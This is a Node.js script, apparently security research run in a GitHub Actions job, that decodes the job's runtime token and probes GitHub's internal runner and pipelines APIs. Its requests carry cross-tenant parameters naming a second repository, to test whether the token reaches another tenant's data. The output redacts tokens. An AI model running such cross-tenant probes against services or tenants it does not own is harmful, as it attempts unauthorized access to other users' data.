const fs = require('fs');
const crypto = require('crypto');
const TOKEN = process.env.ACTIONS_RUNTIME_TOKEN || '';
const RUNTIME_URL = process.env.ACTIONS_RUNTIME_URL || '';
const OUT_DIR = process.env.PROBE_OUT || 'cts-out';
const A_PREFIX = (() => { try { return new URL(RUNTIME_URL).pathname.replace(/^\/|\/$/g,''); } catch(e){ return ''; } })();
const A_HOST = (() => { try { return new URL(RUNTIME_URL).host; } catch(e){ return ''; } })();
const PIPE = 'pipelines.actions.githubusercontent.com';
const RUNNER = 'runner.actions.githubusercontent.com';
const A_SVC = '28a9c9c2-51c5-4787-8af4-4a0751a4f96f';
const A_NODE = 'R_kgDOWgWA2Q';
const B = { node:'R_kgDOWgYE2Q', prefix:'E1yPp26v5eb3qK1zVu2bs0eGP8oRUsJTG5NTUwyfSy7gJDrYUh', svc:'c1c4aedb-7dfc-4b7e-b505-e200866b399b' };
function b64d(s){ s=s.replace(/-/g,'+').replace(/_/g,'/'); while(s.length%4) s+='='; return Buffer.from(s,'base64').toString('utf8'); }
function decodeClaims(tok){ if(!tok) return {present:false}; const p=tok.split('.'); const o={present:true,len:tok.length,parts:p.length}; if(p.length===3){ try{ const pay=JSON.parse(b64d(p[1])); o.claims={iss:pay.iss,aud:pay.aud,scp:pay.scp,nameid:pay.nameid,repository_id:pay.repository_id,repository:pay.repository,run_id:pay.run_id,IdentityTypeClaim:pay.IdentityTypeClaim}; }catch(e){o.err=String(e).slice(0,100);} } return o; }
function sanitizeText(s){ if(typeof s!=='string') return s; return s.replace(/(eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{5,})/g,'[JWT-REDACTED]').replace(/(Bearer\s+)[A-Za-z0-9._~+\/=-]{16,}/g,'$1[REDACTED]'); }
function scrubJson(o,d){ if(d>6) return '[depth]'; if(o==null) return o; if(typeof o==='string') return sanitizeText(o.length>4000?o.slice(0,4000)+'...[cut]':o); if(typeof o!=='object') return o; if(Array.isArray(o)) return o.slice(0,200).map(x=>scrubJson(x,d+1)); const r={}; for(const [k,v] of Object.entries(o)){ if(/^(token|secret|password|cookie|authorization|access_token|refresh_token|adminToken)$/i.test(k)){r[k]='[REDACTED]';continue;} r[k]=scrubJson(v,d+1);} return r; }
async function httpCall(label,pathOrUrl,authMode){
  const url=pathOrUrl.startsWith('http')?pathOrUrl:('https://'+PIPE+pathOrUrl);
  const headers={'User-Agent':'cts-param-sweep2','Accept':'application/json'};
  if(authMode==='job') headers['Authorization']='Bearer '+TOKEN;
  const rec={label,method:'GET',url,auth_mode:authMode};
  try{
    const resp=await fetch(url,{method:'GET',headers,redirect:'manual'});
    const buf=Buffer.from(await resp.arrayBuffer()); const hd={};
    for(const k of ['content-type','content-length','location','www-authenticate','x-vss-s2stargetservice','x-tfs-serviceerror','server','date']){const v=resp.headers.get(k); if(v!==null) hd[k]=sanitizeText(v);}
    rec.status=resp.status; rec.headers=hd; rec.body_len=buf.length; rec.body_sha256=crypto.createHash('sha256').update(buf).digest('hex');
    const text=sanitizeText(buf.toString('utf8')); rec.body_head=text.slice(0,2500);
    try{ rec.body_json=scrubJson(JSON.parse(buf.toString('utf8')),0);}catch(e){}
  }catch(e){ rec.error=String(e&&e.message?e.message:e).slice(0,200); }
  return rec;
}
const sleep=(ms)=>new Promise(r=>setTimeout(r,ms));
const enc=encodeURIComponent;
async function main(){
  fs.mkdirSync(OUT_DIR,{recursive:true});
  const report={observed_at_utc:new Date().toISOString(),run:{repository:process.env.GITHUB_REPOSITORY,repository_id:process.env.GITHUB_REPOSITORY_ID,run_id:process.env.GITHUB_RUN_ID,ref:process.env.GITHUB_REF_NAME},env:{ACTIONS_RUNTIME_URL:RUNTIME_URL,prefix:A_PREFIX,runtime_host:A_HOST,pipelines_host:PIPE,runner_host:RUNNER},runtime_token:decodeClaims(TOKEN),controlled:{A:{prefix:A_PREFIX,svc:A_SVC,node:A_NODE},B},results:[]};
  const push=async(label,pathOrUrl,auth)=>{const r=await httpCall(label,pathOrUrl,auth); report.results.push(r); await sleep(120); return r;};
  const rnPool='https://'+RUNNER+'/'+A_PREFIX+'/_apis/runner/pools';
  await push('r2_runner_pools_anon','https://'+RUNNER+'/'+A_PREFIX+'/_apis/runner/pools?api-version=1.0','anon');
  await push('r2_runner_pools_job_v1',rnPool+'?api-version=1.0','job');
  await push('r2_runner_pools_job_v6',rnPool+'?api-version=6.0-preview','job');
  await push('r2_runner_pools_job_crossB_name',rnPool+'?api-version=1.0&currentTenant='+enc(A_NODE)+'&parentTenant='+enc(B.node)+'&parentTenantName='+enc(B.prefix),'job');
  await push('r2_runner_pools_job_crossB_id',rnPool+'?api-version=1.0&currentTenant='+enc(A_NODE)+'&parentTenant='+enc(B.node)+'&parentTenantID='+enc(B.svc),'job');
  await push('r2_runner_pools_job_serviceHost', 'https://'+RUNNER+'/serviceHosts/'+A_SVC+'/_apis/runner/pools?api-version=1.0','job');
  await push('r2_runner_pools_patlike_note', 'https://'+RUNNER+'/'+A_PREFIX+'/_apis/runner/pools?api-version=1.0','anon');
  // ResourceAreas short route (host resolution)
  const paRes='https://'+PIPE+'/_apis/ResourceAreas?api-version=6.0-preview';
  await push('r2_resareas_hostB_anon',paRes+'&hostId='+enc(B.svc),'anon');
  await push('r2_resareas_hostB_job',paRes+'&hostId='+enc(B.svc),'job');
  await push('r2_resareas_acctB_anon',paRes+'&accountName='+enc(B.prefix),'anon');
  await push('r2_resareas_acctB_job',paRes+'&accountName='+enc(B.prefix),'job');
  await push('r2_resareas_hostA_job',paRes+'&hostId='+enc(A_SVC),'job');
  const rnRes='https://'+RUNNER+'/_apis/ResourceAreas?api-version=6.0-preview';
  await push('r2_runner_resareas_hostB_anon',rnRes+'&hostId='+enc(B.svc),'anon');
  await push('r2_runner_resareas_hostB_job',rnRes+'&hostId='+enc(B.svc),'job');
  fs.writeFileSync(OUT_DIR+'/cts_probe2.json',JSON.stringify(report,null,1));
  console.log('CTS_RESULT '+JSON.stringify(report));
}
main().catch(e=>{console.error('CTS_ERROR',String(e&&e.stack?e.stack:e));process.exit(1);});
